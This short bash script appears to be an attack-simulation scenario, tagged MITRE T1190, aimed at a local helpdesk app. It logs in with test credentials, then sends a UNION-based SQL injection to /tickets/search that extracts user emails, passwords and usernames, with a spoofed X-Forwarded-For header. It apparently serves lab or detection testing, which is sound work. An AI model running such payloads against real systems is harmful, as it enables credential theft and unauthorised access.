#!/usr/bin/env bash
# Scenario 3 : injection SQL sur /tickets/search -- MITRE T1190

curl -s -c cookies.txt -X POST http://127.0.0.1:3000/login \
     -d "email=jdupont@supportdesk.local&password=User_123" -o /dev/null

curl -s -b cookies.txt -X POST http://127.0.0.1:3000/tickets/search \
     -H "X-Forwarded-For: 203.0.113.42" \
     --data-urlencode "search=' UNION SELECT NULL,email,NULL,password,NULL,NULL,NULL,username,NULL,NULL,NULL FROM users-- -"